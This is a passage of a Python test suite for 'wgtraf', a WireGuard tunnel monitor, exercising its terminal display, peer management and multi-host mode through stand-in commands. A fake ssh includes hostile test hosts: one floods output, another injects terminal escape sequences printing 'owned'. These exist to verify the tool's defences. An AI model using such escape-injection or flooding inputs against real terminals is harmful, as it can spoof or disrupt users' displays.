        fcntl.ioctl(slave, termios.TIOCSWINSZ, struct.pack("HHHH", lines, cols, 0, 0))
        shot = os.path.join(TMP, "screen.txt")
        if os.path.exists(shot):
            os.unlink(shot)
        env = {k: v for k, v in os.environ.items() if k not in ("LINES", "COLUMNS")}
        env.update(TERM="xterm-256color", WGTRAF_DIR=M, TZ="UTC", LC_ALL="C.UTF-8", PYTHONUTF8="1",
                   XDG_CONFIG_HOME=os.path.join(TMP, "config"))
        if live:
            env.update(WGTRAF_DIR=LIVE, WG_FAKE=FAKE, HOSTS=HOSTS, PATH=BIN + os.pathsep + env.get("PATH", ""))
        env.update(env_more or {})
        p = subprocess.Popen([sys.executable, TOOL, "monitor", "--snapshot", shot, "--save-dir", TMP]
                             + ([] if live else ["--replay", replay or REPLAY]) + extra,
                             stdin=slave, stdout=slave, stderr=slave, env=env)
        os.close(slave)
        RAW[0] = b""
        start, feed = time.time(), list(feed or [])
        while True:
            busy = bool(feed or sig)
            ready = select.select([master], [], [], 0.05 if busy else 20)[0]
            while feed and time.time() - start >= feed[0][0]:
                os.write(master, feed.pop(0)[1])
            if sig and time.time() - start >= sig[0]:
                p.send_signal(sig[1])
                sig = None
            if not ready:
                if busy and time.time() - start < 20:
                    continue
                p.kill()
                break
            try:
                more = os.read(master, 65536)
                if not more:
                    break
                RAW[0] += more
            except OSError:
                break
        p.wait()
        RCODE[0] = p.returncode
        os.close(master)
        return read(shot) if os.path.exists(shot) else ""

    for cols, lines in ((80, 24), (120, 32), (200, 50)):
        s = screen([], cols, lines)
        rows = s.split("\n")
        check("display %dx%d: the monitor page fills the screen and no more" % (cols, lines),
              (lines + 1, True), (len(rows), max(len(r) for r in rows) <= cols))
        check("display %dx%d: tunnels, peers and events" % (cols, lines), [True] * 7,
              [x in s for x in ("─ Tunnels ─", "─ Peers by name ─", "─ Events ─", "│wg0 ", "carol ",
                                "198.51.100.99:41000", "handshake from 203.0.113.9:51820")])
        s = screen(["--page", "traffic"], cols, lines)
        check("display %dx%d: the traffic page: overall flow, flow by tunnel, top users" % (cols, lines),
              [True] * 6, [x in s for x in ("─ Overall flow ─", "─ Flow by tunnel ─",
                                            "─ Top users by traffic this session ─", "Rx peak",
                                            "1.0 Mb/s", "100%")])
    s = screen([], 80, 24)
    check("display: a replay says so, and shows its own clock", True, "replay  10:13:22" in s.split("\n")[0])
    check("display: 80 columns has no room for the Allowed IPs column, 120 has", (False, True),
          ("Allowed IPs" in s, "Allowed IPs" in screen([], 120, 32)))
    s = screen(["--keys", "t"])
    check("display: t goes to the traffic page", True, "─ Top users by" in s)
    s = screen(["--keys", "tt"])
    check("display: t again goes back", True, "─ Events ─" in s)
    s = screen(["--keys", "tx"])
    check("display: x on the traffic page asks before suspending the top user", True,
          s.rstrip("\n").split("\n")[-1].startswith(" Suspend alice on wg0? y = yes, h = for an hour"))
    s = screen(["--sort", "name", "--keys", "tx"])
    check("display: whatever the order, the cursor starts on the first row", True,
          s.rstrip("\n").split("\n")[-1].startswith(" Suspend alice on wg0? y = yes"))
    s = screen(["--keys", "txh"])
    check("display: h would suspend for an hour; a replay refuses", " This is a replay: nothing was changed",
          s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "txn"])
    check("display: any key but y changes nothing", " Nothing changed", s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "txy"])
    check("display: y would do it; a replay refuses", " This is a replay: nothing was changed",
          s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "tX"])
    check("display: X asks about the whole tunnel", True,
          s.rstrip("\n").split("\n")[-1].startswith(" Suspend tunnel wg0, down for all 4 peers? y = yes"))
    s = screen(["--keys", "\tx"])
    check("display: Tab moves to the tunnels, where x means the tunnel", True,
          s.rstrip("\n").split("\n")[-1].startswith(" Suspend tunnel wg0, down"))
    s = screen(["--filter", "carol", "--keys", "x"])
    check("display: a suspended peer is offered to be resumed", True,
          s.rstrip("\n").split("\n")[-1].startswith(" Resume carol on wg0? y/n"))
    s = screen(["--keys", "d"])
    check("display: d shows the selected peer in detail", [True] * 4,
          [x in s for x in ("─ Peer alice on wg0 ─", "Public key        " + PA, "Latest handshake  0s ago",
                            "Rx session")])
    s = screen(["--keys", "/203.0\n"])
    box = s[s.index("─ Peers by"):s.index("─ Events")]
    listed = [x.split()[1] for x in box.split("\n") if x.startswith("│wg")]
    check("display: / filters the peers", (True, ["bob"]), ("─ Peers by name, matching '203.0' ─" in s, listed))
    s = screen(["--keys", "s"])
    check("display: s changes the order", True, "─ Peers by current rate ─" in s)
    s = screen(["--keys", "p"])
    check("display: p pauses, and says so", True, " PAUSED " in s.split("\n")[0])
    for cols in (72, 80, 100):
        s = screen(["--page", "traffic"], cols, 24)
        last = s.rstrip("\n").split("\n")[-1]
        check("display: at %d columns the key help ends on a whole word" % cols, True,
              last.split("  ")[-1] in wt.KEY_HELP["traffic"] and "x suspend user" in last)
    s = screen(["--keys", "w"])
    saved = [f for f in os.listdir(TMP) if f.startswith("wgtraf-monitor-")]
    check("display: w saves the screen to a text file", (1, True),
          (len(saved), bool(saved) and "─ Tunnels ─" in read(os.path.join(TMP, saved[0]))))
    s = screen([], 60, 15)
    check("display: a terminal that is too small says so", True, "wgtraf needs at least 72x20" in s)
    for theme in wt.THEMES:
        s = screen(["--theme", theme])
        check("display: drawn in the %s theme" % theme, [True] * 3,
              [x in s for x in ("─ Tunnels ─", "─ Peers by name ─", " alice ")])
    s = screen(["--keys", "o"])
    check("display: o opens the options, with the theme in use and what each part looks like",
          [True] * 5, [x in s for x in ("─ Options ─", "Theme      < blue >   white on blue", "a peer that is up",
                                        "Remembered in ", "Enter next choice")])
    s = screen(["--keys", "o\n"])
    saved = json.loads(read(os.path.join(TMP, "config", "wgtraf", "options.json")))
    check("display: Enter takes the next theme, at once, and it is remembered", (True, dict(FIRST, theme="dark")),
          ("Theme      < dark >   light on black" in s, saved))
    s = screen(["--keys", "o"])
    check("display: the next time, that theme is the one in use", True, "Theme      < dark >" in s)
    s = screen(["--keys", "ollh"])
    check("display: l goes on through the themes and h goes back", True, "Theme      < light >" in s)
    s = screen(["--theme", "mono", "--keys", "o"])
    check("display: --theme is for one run, and does not change what is remembered", (True, "light"),
          ("Theme      < mono >" in s, json.loads(read(os.path.join(TMP, "config", "wgtraf", "options.json")))["theme"]))
    s = screen(["--keys", "oo"])
    check("display: o again, or Esc, leaves the options", True, "─ Tunnels ─" in s)
    os.unlink(os.path.join(TMP, "config", "wgtraf", "options.json"))
    s = screen(["--keys", "o"])
    check("display: the options page has the theme, the rates, privacy and the bell",
          [True] * 4, [x in s for x in ("Theme      < blue >", "Rates      < bits >   in bits a second",
                                        "Privacy    < off >   endpoints, addresses and keys are shown",
                                        "Bell       < off >   trouble is only shown")])
    s = screen(["--keys", "oj\n\x1b"])
    check("display: rates in bytes, chosen there, are what the tables then show",
          (True, False, "bytes"), ("Rx B/s" in s, "Rx b/s" in s,
                                   json.loads(read(os.path.join(TMP, "config", "wgtraf", "options.json")))["rates"]))
    s = screen(["--keys", "ojj\n\x1b"])
    check("display: privacy, chosen there, hides endpoints and addresses on the pages, and is remembered too",
          (True, False, True, True), ("(hidden)" in s, "198.51.100" in s or "203.0.113" in s, " alice " in s, "Rx B/s" in s))
    s = screen(["--keys", "d"])
    check("display: in privacy mode a peer's detail shows no key", (True, False), ("Public key        (hidden)" in s, PA in s))
    before = set(os.listdir(TMP))
    s = screen(["--keys", "w"])
    kept = [f for f in set(os.listdir(TMP)) - before if f.startswith("wgtraf-monitor-")]
    text = read(os.path.join(TMP, kept[0])) if kept else ""
    check("display: and a screen saved then has none of it either", (1, True, False),
          (len(kept), "(hidden)" in text, "198.51.100" in text or "203.0.113" in text))
    os.unlink(os.path.join(TMP, "config", "wgtraf", "options.json"))
    s = screen(["--private", "--rates", "bytes"])
    check("display: --private and --rates are for one run, and save nothing", (True, True, False),
          ("(hidden)" in s, "Rx B/s" in s, os.path.exists(os.path.join(TMP, "config", "wgtraf", "options.json"))))
    DOWN = os.path.join(TMP, "replay-down.txt")
    write(DOWN, "@ %d\n%s@ %d\n%s@ %d\n" % (T0, F[0], T0 + 1, F[1], T0 + 2))
    s = screen([], replay=DOWN)
    quiet = RAW[0]
    s = screen(["--bell", "bell"], replay=DOWN)
    rang = RAW[0]
    s = screen(["--bell", "flash"], replay=DOWN)
    flashed = RAW[0]
    s = screen(["--bell", "bell"])
    calm = RAW[0]
    check("display: with the bell on, a tunnel going down rings the terminal; off, or with no trouble, it does not",
          (False, True, False), (b"\x07" in quiet, b"\x07" in rang, b"\x07" in calm))
    if CAPS["flash"]:
        check("display: flash is the same without the sound", (True, False),
              (b"\x1b[?5h" in flashed, b"\x07" in flashed))
    else:       # FreeBSD's terminal database gives xterm no flash: curses then rings instead
        check("display: on a terminal that cannot flash, flash is the bell", True, b"\x07" in flashed)
    s = screen(["--keys", "?"])
    check("display: ? lists the keys", [True] * 3, [x in s for x in ("─ Keys ─", "the traffic page", "Esc back")])
    s = screen(["--keys", "??"])
    check("display: and ? again leaves", True, "─ Tunnels ─" in s)
    s = screen(["--keys", "a"])
    check("display: a asks where peers reach this server, when the tunnel does not say", True,
          s.rstrip("\n").split("\n")[-1].startswith(" Public name or address of this server"))
    s = screen(["--keys", "avpn.example.com\nzed"])
    check("display: then the new peer's name, typed on the status line",
          " Name for the new peer on wg0: zed_   (Enter, or Esc to leave it)", s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "avpn.example.com\nzed\n"])
    check("display: a replay adds nothing", " This is a replay: nothing was changed", s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "a\x1b"])
    check("display: Esc leaves a question unanswered", " Nothing changed", s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "e"])
    check("display: e offers what can be changed",
          " Change alice: n name, l rate limit, q quota, e expiry, k new key", s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "ek"])
    check("display: e then k asks before giving a peer a new key", True,
          s.rstrip("\n").split("\n")[-1].startswith(" Give alice a new key? Its present configuration stops"))
    s = screen(["--keys", "jD"])
    check("display: j moves down; D asks before removing", " Remove bob from wg0 for good? y/n",
          s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "\tu"])
    check("display: u on a running tunnel offers to take it down", " Take tunnel wg0 down for all 4 peers? y/n",
          s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "\tju"])
    check("display: and on a suspended one to resume it", " Resume tunnel wg1? y/n", s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "U"])
    check("display: U asks before undoing the last change to a tunnel", True,
          s.rstrip("\n").split("\n")[-1].startswith(" Put wg0's file back as it was before the last change"))
    s = screen(["--keys", "R"])
    check("display: R asks before restarting", True,
          s.rstrip("\n").split("\n")[-1].startswith(" Restart tunnel wg0? Its 4 peers are cut off"))

    # The display for real: no replay, but wg, wg-quick, tc, ip, systemctl and qrencode are stand-ins that
    # answer from files and write down what they were asked. The tunnel is not called wg0 on purpose.
    BIN, FAKE, LIVE, HOSTS = (os.path.join(TMP, x) for x in ("bin", "fake", "live", "hosts"))
    for x in (BIN, FAKE, HOSTS):
        os.mkdir(x)
    for name, body in (
            ("wg", 'case "$1 $2" in "show all") if [ -s "$WG_FAKE/up" ]; then cat "$WG_FAKE/dump"; fi;; '
                   '"show interfaces") cat "$WG_FAKE/up";; '
                   'syncconf*) cp "$3" "$WG_FAKE/synced";; esac'),
            ("wg-quick", 'if [ "$1" = up ]; then echo wgt9 > "$WG_FAKE/up"; else : > "$WG_FAKE/up"; fi'),
            ("tc", ":"), ("ip", ":"), ("systemctl", "exit 1"),
            ("qrencode", 'cat > /dev/null; for i in 1 2 3 4 5; do echo "QR QR QR QR"; done')):
        write(os.path.join(BIN, name), '#!/bin/sh\necho "%s $*" >> "$WG_FAKE/calls"\n%s\n' % (name, body))
        os.chmod(os.path.join(BIN, name), 0o755)
    LCONF = os.path.join(LIVE, "wgt9.conf")
    sysm.up.add("wgt9")
    wg("--dir", LIVE, "add", "wgt9", "--address", "127.9.0.1/24", "--endpoint", "vpn.example.com")
    for who in ("alice", "bob"):
        wg("--dir", LIVE, "peer", "add", "wgt9", who)

    def lconf():
        return wt.Conf.parse(read(LCONF))

    def called():
        """What the stand-ins were asked since the last look, without the monitor's own reading."""
        try:
            out = [x for x in read(os.path.join(FAKE, "calls")).splitlines() if not x.startswith("wg show")]
        except OSError:
            out = []
        write(os.path.join(FAKE, "calls"), "")
        return out

    def running_now():
        rows = ["\t".join(["wgt9", "(hidden)", wt.public_of(lconf().interface.get("PrivateKey")), "51820", "off"])]
        for i, p in enumerate(x for x in lconf().peers if not x.suspended):
            rows.append("\t".join(["wgt9", p.get("PublicKey"), "(none)", "198.51.100.%d:4000" % (i + 7),
                                    p.values("AllowedIPs")[0], str(int(time.time()) - 5), "1000", "2000", "off"]))
        write(os.path.join(FAKE, "dump"), "\n".join(rows) + "\n")
        write(os.path.join(FAKE, "up"), "wgt9\n")
        called()

    running_now()
    s = screen([], live=True)
    check("display, live: reads the running tunnel through wg", [True] * 3,
          [x in s for x in ("│wgt9 ", " alice ", "198.51.100.8:4000")])
    s = screen(["--keys", "g"])
    check("display: g in a replay has nobody to ping", " This is a replay: there is nobody to ping",
          s.rstrip("\n").split("\n")[-1])
    s = screen(["--keys", "g", "--snapshot-after", "2.6"], live=True)
    row = [x for x in s.split("\n") if x.startswith("│wgt9") and " alice " in x]
    if LOOP_WIDE:
        check("display, live: g pings the peers that are up (here on the loopback) and shows how long they take",
              (True, True),
              ("Ping" in s, bool(row) and (row[0].rstrip("│ ").endswith("ms") or "ping:" in s.split("\n")[0])))
    else:
        check("display, live: g starts the pinging (nothing answers on these loopback addresses here)", True,
              "Ping" in s)
    s = screen(["--keys", "xy"], live=True)
    check("display, live: x then y suspends the peer: in the file, and out of the running tunnel",
          (True, True, True, False),
          ("alice on wgt9 suspended" in s.rstrip("\n").split("\n")[-1], lconf().find_peer("alice").suspended,
           any(x.startswith("wg syncconf wgt9") for x in called()),
           lconf().find_peer("alice").get("PublicKey") in read(os.path.join(FAKE, "synced"))))
    running_now()
    s = screen(["--keys", "xh"], live=True)
    check("display, live: on a suspended peer x offers to resume, and h is not an answer to that",
          (" Nothing changed", True), (s.rstrip("\n").split("\n")[-1], lconf().find_peer("alice").suspended))
    s = screen(["--keys", "xy"], live=True)
    check("display, live: x then y resumes it", (True, False),
          ("alice on wgt9 resumed" in s, lconf().find_peer("alice").suspended))
    running_now()
    s = screen(["--keys", "jxh"], live=True)
    back = wt.from_iso(lconf().find_peer("bob").cget("Resume")) - time.time()
    check("display, live: x then h suspends for an hour", (True, True), (lconf().find_peer("bob").suspended,
                                                                           3500 < back < 3700))
    wg("--dir", LIVE, "resume", "wgt9", "bob")
    running_now()
    s = screen(["--keys", "acarol\n"], 100, 30, live=True)
    carol = lconf().find_peer("carol")
    check("display, live: a adds a peer and shows its configuration once",
          (["127.9.0.4/32"], [True] * 5),
          (carol.values("AllowedIPs"),
           [x in s for x in ("─ New peer carol ─", "carol added to wgt9: 127.9.0.4/32", "│[Interface]",
                             "│Endpoint = vpn.example.com:51820", "w save to a file")]))
    shown = [x for x in s.split("\n") if x.startswith("│PrivateKey = ")][0].split()[2].rstrip("│")
    check("display, live: the key on the screen is the new peer's own", carol.get("PublicKey"), wt.public_of(shown))
    s = screen(["--keys", "agone\n", "--secret-seconds", "1", "--snapshot-after", "3"], 100, 30, live=True)
    check("display, live: a new configuration is not left on the screen for ever", (True, False, True),
          ("has been cleared from it" in s, "PrivateKey" in s, any(p.name == "gone" for p in lconf().peers)))
    wg("--dir", LIVE, "peer", "remove", "wgt9", "gone")
    s = screen(["--keys", "adave\nw"], 100, 30, live=True)
    saved = os.path.join(TMP, "dave.conf")
    check("display, live: w saves that configuration to a file only its owner can read",
          (True, 0o600, lconf().find_peer("dave").get("PublicKey")),
          ("Saved " in s, os.stat(saved).st_mode & 0o777,
           wt.public_of(wt.Conf.parse(read(saved)).interface.get("PrivateKey"))))
    s = screen(["--keys", "aerin\nc"], 100, 30, live=True)
    check("display, live: c shows it as a QR code", [True, True], [x in s for x in ("QR code (c hides it)", "QR QR QR QR")])
    s = screen(["--keys", "afrank\n\x1b"], 100, 30, live=True)
    check("display, live: Esc leaves that page, and the new peer is in the list (not yet in the tunnel)",
          (True, True, False), ("─ Peers by name ─" in s, any(x.startswith("│wgt9") and " frank " in x and " off " in x
                                                               for x in s.split("\n")), "PrivateKey" in s))
    s = screen(["--keys", "a  \n"], live=True)
    check("display, live: an empty name adds nothing", (" Nothing changed", 6),
          (s.rstrip("\n").split("\n")[-1], len(lconf().peers)))
    s = screen(["--keys", "abad name!\n"], live=True)
    check("display, live: a name wgtraf refuses is refused on the status line", True,
          "is not a peer name" in s.rstrip("\n").split("\n")[-1])
    running_now()
    s = screen(["--keys", "el2M\n"], live=True)
    check("display, live: e then l sets a rate limit, and the kernel is told",
          ("2M/2M", True), (lconf().find_peer("alice").cget("Limit"), "tc qdisc add dev wgt9 clsact" in called()))
    s = screen(["--keys", "eq5G/day\n"], live=True)
    s = screen(["--keys", "ee30d\n"], live=True)
    s = screen(["--keys", "enalice-laptop\n"], live=True)
    al9 = lconf().find_peer("alice-laptop")
    check("display, live: e then q, e, n set a quota, an expiry and a new name",
          ("5G/day", True, "2M/2M"), (al9.cget("Quota"), bool(al9.cget("Expires")), al9.cget("Limit")))
    old_key = lconf().find_peer("alice-laptop").get("PublicKey")
    s = screen(["--keys", "eky"], 100, 30, live=True)
    shown = [x for x in s.split("\n") if x.startswith("│PrivateKey = ")]
    check("display, live: e, k, y gives the peer a new key and shows its new configuration",
          (True, True, True),
          ("─ New key for alice-laptop ─" in s, lconf().find_peer("alice-laptop").get("PublicKey") != old_key,
           bool(shown) and wt.public_of(shown[0].split()[2].rstrip("│")) == lconf().find_peer("alice-laptop").get("PublicKey")))
    running_now()       # the tunnel as the file now has it: no row left over for the old key
    s = screen(["--keys", "elnonsense\n"], live=True)
    check("display, live: a value wgtraf refuses changes nothing", (True, "2M/2M"),
          ("is not a rate" in s.rstrip("\n").split("\n")[-1], lconf().find_peer("alice-laptop").cget("Limit")))
    names = sorted(p.name for p in lconf().peers)
    s = screen(["--keys", "anew-one\n\x1bUy"], 100, 30, live=True)
    check("display, live: U then y undoes the last change, here the peer just added",
          (True, names), ("its file is as it was before the last change" in s, sorted(p.name for p in lconf().peers)))
    s = screen(["--keys", "Dn"], live=True)
    check("display, live: D then anything but y removes nothing", 6, len(lconf().peers))
    s = screen(["--keys", "Dy"], live=True)
    check("display, live: D then y removes the peer", (5, False, True),
          (len(lconf().peers), any(p.name == "alice-laptop" for p in lconf().peers), "removed from wgt9" in s))
    called()
    s = screen(["--keys", "\tuy"], live=True)
    check("display, live: u then y takes the tunnel down", (True, True),
          ("wgt9 is down" in s, any(x.startswith("wg-quick down ") for x in called())))
    s = screen(["--keys", "\tuy"], live=True)
    check("display, live: and up again", (True, True), ("wgt9 is up" in s, any(x.startswith("wg-quick up ") for x in called())))
    s = screen(["--keys", "Ry"], live=True)
    check("display, live: R then y restarts it", ["wg-quick down", "wg-quick up"],
          [" ".join(x.split()[:2]) for x in called() if x.startswith("wg-quick")])
    s = screen(["--keys", "\txy"], live=True)
    check("display, live: x on the tunnels suspends the tunnel", ("yes", True),
          (lconf().interface.cget("Suspended"), "wgt9 suspended" in s))
    s = screen(["--keys", "\txy"], live=True)
    check("display, live: and resumes it", (None, True), (lconf().interface.cget("Suspended"), "wgt9 is up" in s))
    s = screen(["--keys", "a" + YAMADA + "\n"], 100, 30, live=True)
    check("display, live: a name typed in Japanese is taken", (True, True),
          (any(p.name == YAMADA for p in lconf().peers), "─ New peer %s ─" % YAMADA in s))
    s = screen([], live=True)
    framed = [x for x in s.split("\n") if x.startswith("│")]
    check("display, live: and with it on the screen every row still ends at the right edge",
          (True, {80}), (any(YAMADA in x for x in framed), {wt.wlen(x) for x in framed}))
    s = screen(["--keys", "/" + YAMADA[:1] + "\n"], live=True)
    check("display, live: the filter takes it too", True, "matching '%s'" % YAMADA[:1] in s)
    s = screen(["--save-dir", LIVE, "--keys", "aeve\nw"], 100, 30, live=True)
    check("display, live: a new peer's configuration is not saved among the tunnels, where it would be one",
          (True, False), ("Not saved" in s, os.path.exists(os.path.join(LIVE, "eve.conf"))))
    # Other hosts: a stand-in ssh that runs the command here, as if on a host that has its own files and
    # its own tunnel, for the hosts that have a directory; any other host cannot be reached.
    write(os.path.join(BIN, "ssh"), """#!/bin/sh
while [ "${1#-}" != "$1" ]; do shift; [ "$1" = BatchMode=yes ] || [ "${1#ConnectTimeout}" != "$1" ] || [ "${1#ServerAlive}" != "$1" ] && shift; done
host=$1; shift
[ "$host" = flood ] && { dd if=/dev/zero bs=1000 count=5000 2>/dev/null | tr '\\0' x; sleep 20; exit 0; }
[ "$host" = evil ] && { printf '\\033[2J\\033[31mowned\\007\\n' >&2; exit 1; }
[ -d "$HOSTS/$host" ] || { echo "ssh: connect to host $host port 22: No route to host" >&2; exit 255; }
WG_FAKE="$HOSTS/$host" WGTRAF_DIR="$HOSTS/$host/wireguard" exec sh -c "$*"
""")
    os.chmod(os.path.join(BIN, "ssh"), 0o755)
    REMOTE = "%s %s" % (shlex.quote(sys.executable), shlex.quote(TOOL))
    for n, (host, people) in enumerate((("osaka", ("alice", "bob")), ("toronto", ("carol",)))):
        d = os.path.join(HOSTS, host, "wireguard")
        os.makedirs(d)
        wg("--dir", d, "add", "wgt9", "--address", "127.9.%d.1/24" % (n + 1), "--endpoint", host + ".example.com")
        rows = ["\t".join(["wgt9", "(hidden)", "PUB", "51820", "off"])]
        for i, who in enumerate(people):
            wg("--dir", d, "peer", "add", "wgt9", who)
            key = wt.Conf.parse(read(os.path.join(d, "wgt9.conf"))).find_peer(who).get("PublicKey")
            rows.append("\t".join(["wgt9", key, "(none)", "198.51.100.%d:4000" % (i + 20), "127.9.%d.%d/32" % (n + 1, i + 2),
                                    str(int(time.time()) - 5), "1000", "2000", "off"]))
        write(os.path.join(HOSTS, host, "dump"), "\n".join(rows) + "\n")
        write(os.path.join(HOSTS, host, "up"), "wgt9\n")
    far_env = dict(os.environ, WGTRAF_DIR=LIVE, WG_FAKE=FAKE, HOSTS=HOSTS, TZ="UTC",
                   PATH=BIN + os.pathsep + os.environ.get("PATH", ""))

    def far_run(*argv):
        p = subprocess.run([sys.executable, TOOL] + list(argv) + ["--remote-wgtraf", REMOTE], env=far_env,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True)
        return p.returncode, p.stdout, p.stderr

    def osaka_conf():
        return wt.Conf.parse(read(os.path.join(HOSTS, "osaka", "wireguard", "wgt9.conf")))

    rc, out, err = far_run("status", "--host", "osaka,toronto", "--json", "--seconds", "1")
    seen = json.loads(out)["tunnels"] if rc == 0 else []
    check("hosts: status over ssh shows every host's tunnels, each under its host's name",
          (0, ["osaka:wgt9", "toronto:wgt9"], [["alice", "bob"], ["carol"]], ["up", "up"]),
          (rc, [t["name"] for t in seen], [[p["name"] for p in t["peers"]] for t in seen], [t["state"] for t in seen]))
    named = []
    for only in ("wgt9", "toronto:wgt9", "wgt8"):
        rc, out, err = far_run("status", "--host", "osaka,toronto", "--json", "--seconds", "0", "--interface", only)
        named.append((rc, [t["name"] for t in json.loads(out)["tunnels"]] if rc == 0 and out.startswith("{") else out[:40]))
    check("hosts: --interface with a bare name is that tunnel on every host, with HOST:TUNNEL the one, and no other",
          [(0, ["osaka:wgt9", "toronto:wgt9"]), (0, ["toronto:wgt9"]), (0, [])], named)
    rc, out, err = far_run("status", "--host", "osaka,nowhere", "--seconds", "0")
    check("hosts: one that cannot be reached is said so, and the others are still shown",
          (0, True, True), (rc, "nowhere: ssh: connect to host nowhere" in err, "osaka:wgt9" in out))
    began = time.time()
    rc, out, err = far_run("status", "--host", "osaka,flood", "--seconds", "0")
    check("hosts: one that sends megabytes with no end of line is cut off, not held in memory",
          (0, True, True, True), (rc, "flood: sent over 4 MiB without the end of a sample" in err, "osaka:wgt9" in out,
                                  time.time() - began < 15))
    rc, out, err = far_run("status", "--host", "osaka,evil", "--seconds", "0")
    check("hosts: escape sequences in what a host says do not reach the terminal",
          (True, False, False), ("evil: [2J[31mowned" in err, "\x1b" in err + out, "\x07" in err + out))
    # Asked afresh, and of the real ping: 'times' has meant something else since, and a host may
    # ping without being root (or may not, as in a package builder's own user and namespace).
    may_ping = REAL_PING("127.9.0.2", 2, 0.2) if LOOP_WIDE else None
    if not LOOP_WIDE:
        print("skip  hosts pinging their peers on the loopback: only 127.0.0.1 answers here")
    elif not may_ping:
        print("skip  hosts pinging their peers on the loopback: this process may not ping")
    else:
        rc, out, err = far_run("status", "--host", "osaka", "--ping", "--seconds", "2.5", "--json")
        pings = [p["ping"] for p in json.loads(out)["tunnels"][0]["peers"]] if rc == 0 else []
        check("hosts: --ping has each host ping its own peers (here on the loopback) and report, in "
              "less than a millisecond's round trip each", (0, True),
              (rc, bool(pings) and all(isinstance(x, float) and 0 < x < 0.05 for x in pings)))
        s = screen(["--host", "osaka,toronto", "--remote-wgtraf", REMOTE, "--keys", "g", "--keys-after", "2",
                    "--snapshot-after", "7"], 100, 30, live=True)
        row = [x for x in s.split("\n") if x.startswith("│osaka:wgt9") and " alice " in x]
        check("display, hosts: g has the hosts ping, and the Ping column fills in", (True, True),
              ("Ping" in s, bool(row) and "ms" in row[0]))
    began = time.time()
    rc, out, err = wt.run_bounded([sys.executable, "-c", "import sys; sys.stdout.write('x' * 50000000)"], limit=1000000, timeout=20)
    check("hosts: a command that says far too much is cut off, not held in memory", (None, True, True),
          (rc, len(out) <= 1000000, time.time() - began < 15))
    rc, out, err = wt.run_bounded([sys.executable, "-c", "import sys; sys.stdout.buffer.write(b'ok\\xff\\n'); sys.exit(3)"])
    check("hosts: and one that says something that is not text is still read", (3, "ok\ufffd\n"),
          (rc, out.decode("utf-8", "replace")))
    rc, out, err = wt.run_bounded([sys.executable, "-c", "import time; time.sleep(30)"], timeout=1.0)
    check("hosts: one that never answers is given up on", None, rc)
    rc, out, err = far_run("top", "--host", "local,toronto", "--seconds", "0.5", "--sort", "total")
    check("hosts: 'local' in the list is this machine", (0, True, True),
          (rc, "local:wgt9" in out, "toronto:wgt9" in out))
    HOSTED = ["--host", "osaka,toronto", "--remote-wgtraf", REMOTE]
    s = screen(HOSTED + ["--snapshot-after", "2"], live=True)
    check("display, hosts: one screen for all of them", [True] * 5,
          [x in s for x in ("WireGuard tunnels on 2 hosts", "│osaka:wgt9 ", "│toronto:wgt9 ", " carol ", "198.51.100.21:4000")])
    check("display, hosts: at 80 columns no row runs off the edge", True,
          all(len(x) <= 80 for x in s.split("\n")) and any(x.rstrip("│ ").endswith(" up") for x in s.split("\n")))
    s = screen(HOSTED + ["--keys", "xy", "--keys-after", "2"], live=True)
    check("display, hosts: x then y suspends a peer on the host it is on, and on no other",
          (True, True, False), ("alice on wgt9 suspended" in s, osaka_conf().find_peer("alice").suspended,
                                "#suspended#" in read(os.path.join(HOSTS, "toronto", "wireguard", "wgt9.conf"))))
    whole = read(os.path.join(HOSTS, "osaka", "dump"))       # the stand-in tunnel does not drop the peer itself
    write(os.path.join(HOSTS, "osaka", "dump"),
          "".join(x + "\n" for x in whole.splitlines() if osaka_conf().find_peer("alice").get("PublicKey") not in x))
    s = screen(HOSTED + ["--keys", "xy", "--keys-after", "2"], live=True)
    write(os.path.join(HOSTS, "osaka", "dump"), whole)
    check("display, hosts: and resumes it there", (True, False),
          ("alice on wgt9 resumed" in s, osaka_conf().find_peer("alice").suspended))
    s = screen(HOSTED + ["--keys", "jjadan\n", "--keys-after", "2"], 100, 30, live=True)
    toronto_conf = wt.Conf.parse(read(os.path.join(HOSTS, "toronto", "wireguard", "wgt9.conf")))
    check("display, hosts: a adds a peer on the selected peer's host and shows its configuration here",
          (True, [True] * 3), (any(p.name == "dan" for p in toronto_conf.peers),
                               [x in s for x in ("─ New peer dan ─", "│Endpoint = toronto.example.com:51820",
                                                 "│PrivateKey = ")]))
    s = screen(["--host", "osaka,nowhere", "--remote-wgtraf", REMOTE, "--snapshot-after", "2"], 120, 30, live=True)
    check("display, hosts: a host that cannot be reached is named in the title bar, the rest carries on",
          (True, True), ("nowhere: ssh: connect to host nowhere" in s.split("\n")[0], "│osaka:wgt9 " in s))
    check("display, live: nothing but the stand-ins was ever run", [],
          [x for x in read(os.path.join(FAKE, "calls")).splitlines()
           if x.split()[0] not in ("wg", "wg-quick", "tc", "ip", "systemctl", "qrencode", "ssh")])
    p = subprocess.run([sys.executable, TOOL, "monitor", "--replay", REPLAY, "--dump", "--dir", M],
                       stdout=subprocess.PIPE, universal_newlines=True, env=dict(os.environ, TZ="UTC"))
    check("monitor --dump: one line per event",
          ["2025-12-16 10:13:22 wg0 alice rekey new handshake",
           "2025-12-16 10:13:22 wg0 alice roam 198.51.100.7:40000 -> 198.51.100.99:41000",
           "2025-12-16 10:13:22 wg0 bob up handshake from 203.0.113.9:51820"], p.stdout.splitlines())
else:
    print("skip  the display itself: no curses or no pty here")

if have_screen:
    # -- what the review of 0.16 found, in the display
    OPTS = os.path.join(TMP, "config", "wgtraf", "options.json")
    wg("--dir", LIVE, "peer", "add", "wgt9", "aaa-first")
    running_now()
    before = read(LCONF)
    s = screen(["--snapshot-after", "2.5"], live=True, feed=[(1.2, b"Dy")])
    check("display, live: keys typed before a question is on the screen do not answer it",
          (True, True), (read(LCONF) == before, "for good? y/n" in s.rstrip("\n").split("\n")[-1]))
    s = screen(["--snapshot-after", "3.4"], live=True, feed=[(1.2, b"D"), (2.4, b"y")])
    check("display, live: a key pressed once the question has been read does",
